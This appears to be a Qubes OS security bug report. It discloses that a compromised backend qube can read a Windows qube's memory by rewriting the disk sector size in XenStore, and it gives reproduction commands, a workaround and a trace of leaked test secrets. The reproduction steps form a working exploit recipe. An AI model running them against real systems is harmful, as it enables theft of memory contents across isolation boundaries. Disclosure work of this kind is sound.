### Qubes OS release

R4.3.2, `qubes-windows-tools-4.3.0-1` (xenvbd version <version>)

### Brief summary

A compromised qube that provides a block device to a Windows qube can read memory of that Windows qube by changing the sector size of the disk in XenStore while it is attached. This needs Qubes Windows Tools and a block device attached from that qube, for example a USB drive from sys-usb, so no default setup is affected. On R4.3.2 with Windows 11, one 4 KiB write arrived in the other qube followed by seven pages of other memory of the Windows qube.

### Steps to reproduce

1. Create a Windows 11 qube `win11` and install Qubes Windows Tools 4.3.0-1 in it.
2. In an AppVM `storage`, run `truncate -s 128M disk.img`.
3. In `storage`, run `sudo losetup -f --show disk.img`. It prints `/dev/loop0`.
4. In dom0, run `qvm-block attach win11 storage:loop0`.
5. In `win11`, write 512 bytes to the new disk, raw and unbuffered.
6. In dom0, run `xl domid win11`.
7. In `storage`, run `sudo xenstore-write backend/vbd/<that number>/51840/sector-size 4096`.
8. In `win11`, write 4096 bytes at offset 1 MiB of the disk, raw and unbuffered.
9. In `storage`, read `disk.img` at offsets 1 MiB and 8 MiB.

The proof folder linked below has programs for steps 5, 8 and 9, and one script that runs all steps from dom0.

### Expected behavior

`disk.img` holds only the bytes written in steps 5 and 8, at the offsets they were written to.

### Actual behavior

`disk.img` is empty at 1 MiB. At 8 MiB it holds the 4096 bytes and then seven more pages from the memory of `win11`. One of them is a page of a buffer that another process was writing to its system disk.

```
REGION W1PAGE-unshifted(lba512=2048) off=0x100000 len=4096 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-shifted-x8(lba512=2048) off=0x800000 len=32768 nonzero=24591 trigger_bytes=4096 other_nonzero=20495 victim_secret_hits=64
  page+0x01000 nonzero=4096 trigger_bytes=0 other_nonzero=4096 victim_secret_hits=64
```

### Additional information

Workaround: don't attach block devices from less trusted qubes to Windows qubes. Without an attached device the other qube has no backend entry to change.

Limits: the other qube can't choose which pages it gets, and no run showed memory of the Windows qube being overwritten. Disks that dom0 provides are not a way in.

Affected: xenvbd version <version> as built for Qubes Windows Tools 4.3.0-1 (pvdrivers pin `db1af4dede92`). Upstream master `df4cd2c55715` has the same code.

Upstream report: UPSTREAM_ARCHIVE_URL. `SUPPORT.md` of Xen says that the Windows frontends trust the backend, so I reported it there as a normal bug. Qubes takes PV driver updates from upstream.

Logs, scripts and a tested reference change: PROOF_URL

<details><summary>Observed trace (driver as shipped, sector size changed from 512 to 4096)</summary>

```
--- 2026-12-14T19:18:06Z MUTATION FROM INSIDE THE BACKEND QUBE storage (root) ---
backend-qube=storage user=root
XS_WRITE_OK tool=xenstore-write
DOM0_VIEW /local/domain/398/backend/vbd/414/51840/sector-size=4096
GO_SET
TRIGGER_WAIT_RC=0 phase=write alive=yes
win11                               414  4096     4     r-----     238.0
2026-12-14T19:18:03.5689903Z OPENED disk=3 phase=write
2026-12-14T19:18:03.5705585Z WRITE tag=BASELINE lba512=100 len=512 bufoff=0x0 ok=True written=512 err=0
2026-12-14T19:18:03.5705585Z WAITING_FOR C:\sgtest\go-write
2026-12-14T19:18:10.6605847Z GO
2026-12-14T19:18:10.6605847Z WRITE tag=W1PAGE lba512=2048 len=4096 bufoff=0x0 ok=True written=4096 err=0
2026-12-14T19:18:10.6605847Z WRITE tag=W2SECT_E00 lba512=1024 len=512 bufoff=0xE00 ok=True written=512 err=0
2026-12-14T19:18:10.6605847Z WRITE tag=W3SECT_000 lba512=3072 len=512 bufoff=0x0 ok=True written=512 err=0
2026-12-14T19:18:10.6697180Z WRITE tag=W4FOURPAGES lba512=4096 len=16384 bufoff=0x0 ok=False written=0 err=1117
2026-12-14T19:18:10.6697180Z DONE
2026-12-14T19:18:00.5111431Z VICTIM_PASS 1 corrupted_lines=0
2026-12-14T19:18:03.7073883Z VICTIM_PASS 2 corrupted_lines=0
2026-12-14T19:18:06.7286547Z VICTIM_PASS 3 corrupted_lines=0
2026-12-14T19:18:09.4991941Z VICTIM_PASS 4 corrupted_lines=0
2026-12-14T19:18:12.2025554Z VICTIM_PASS 5 corrupted_lines=0
2026-12-14T19:18:14.6716716Z VICTIM_PASS 6 corrupted_lines=0
--- 2026-12-14T19:18:17Z BACKEND VIEW OF ITS OWN IMAGE (in storage) ---
IMAGE /home/user/disk.img size=134217728
REGION BASELINE-unshifted(lba512=100) off=0xc800 len=512 nonzero=512 trigger_bytes=512 other_nonzero=0 victim_secret_hits=0
  page+0x00000 nonzero=512 trigger_bytes=512 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-unshifted(lba512=2048) off=0x100000 len=4096 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-shifted-x8(lba512=2048) off=0x800000 len=32768 nonzero=24591 trigger_bytes=4096 other_nonzero=20495 victim_secret_hits=64
  page+0x00000 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
  page+0x01000 nonzero=4096 trigger_bytes=0 other_nonzero=4096 victim_secret_hits=64
    first_foreign_byte_at=+0x1000 hex=544553542d56494354494d2d5345435245542d3030303030343139343234302d696e2d616e6f746865722d70726f6365
    ascii=TEST-VICTIM-SECRET-000004194240-in-another-process-memory-01234\nTEST-VICTIM-SECRET-000004194241-
  page+0x02000 nonzero=2632 trigger_bytes=0 other_nonzero=2632 victim_secret_hits=0
    first_foreign_byte_at=+0x2063 hex=f0ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff
    ascii=\xf0\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff
  page+0x03000 nonzero=3665 trigger_bytes=0 other_nonzero=3665 victim_secret_hits=0
    first_foreign_byte_at=+0x3000 hex=ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff0300ffff
    ascii=\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff
  page+0x04000 nonzero=1551 trigger_bytes=0 other_nonzero=1551 victim_secret_hits=0
    first_foreign_byte_at=+0x4000 hex=ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff01000700feffffffffffffffffffffffffff
    ascii=\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x01\x00\x07\x00\xfe
  page+0x05000 nonzero=3065 trigger_bytes=0 other_nonzero=3065 victim_secret_hits=0
    first_foreign_byte_at=+0x5000 hex=ffff0f00ffffffffffffff0fffffffff1f00fc0ff8ff0f00fcffffffffff0100fcffffffffff01e0ffff1f00fcffffff
    ascii=\xff\xff\x0f\x00\xff\xff\xff\xff\xff\xff\xff\x0f\xff\xff\xff\xff\x1f\x00\xfc\x0f\xf8\xff\x0f\x00\xfc\xff\xff\xff\xff\xff\x01\x00\xfc\xff\xff
  page+0x06000 nonzero=2161 trigger_bytes=0 other_nonzero=2161 victim_secret_hits=0
    first_foreign_byte_at=+0x6000 hex=ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff
    ascii=\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff
  page+0x07000 nonzero=3325 trigger_bytes=0 other_nonzero=3325 victim_secret_hits=0
    first_foreign_byte_at=+0x7000 hex=e61fc25354b227e4c596666eaff183db81882ea9d80000005302007027d600004233c253b4454bc1baeeae86410e96b3
    ascii=\xe6\x1f\xc2ST\xb2'\xe4\xc5\x96fn\xaf\xf1\x83\xdb\x81\x88.\xa9\xd8\x00\x00\x00S\x02\x00p'\xd6\x00\x00B3\xc2S\xb4EK\xc1\xba\xee\xae\x86A\x0e\
REGION W2SECT_E00-unshifted(lba512=1024) off=0x80000 len=512 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W2SECT_E00-shifted-x8(lba512=1024) off=0x400000 len=4096 nonzero=4096 trigger_bytes=512 other_nonzero=3584 victim_secret_hits=56
  page+0x00000 nonzero=4096 trigger_bytes=512 other_nonzero=3584 victim_secret_hits=56
    first_foreign_byte_at=+0x200 hex=544553542d56494354494d2d5345435245542d3030303030343139343234302d696e2d616e6f746865722d70726f6365
    ascii=TEST-VICTIM-SECRET-000004194240-in-another-process-memory-01234\nTEST-VICTIM-SECRET-000004194241-
REGION W3SECT_000-unshifted(lba512=3072) off=0x180000 len=512 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W3SECT_000-shifted-x8(lba512=3072) off=0xc00000 len=4096 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
  page+0x00000 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
REGION W4FOURPAGES-unshifted(lba512=4096) off=0x200000 len=16384 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W4FOURPAGES-shifted-x8(lba512=4096) off=0x1000000 len=131072 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
TOTAL victim_secret_hits_in_image=120
```

</details>

Models used: finding by Gemini 4 Carbon and Gemini 4 Neon, verification by Claude Opus 5.5 and Gemini 4 Neon, second review by Claude Opus 5.5, reference fix and its tests by Claude Fable 5.2 with setup steps by Claude Opus 5.5 and status checks by GPT 6.3 Astra, review by GPT 6.3 Astra, Gemini 4 Neon and Claude Opus 5.5, text by Claude Fable 5.2.
Written with AI assistance.
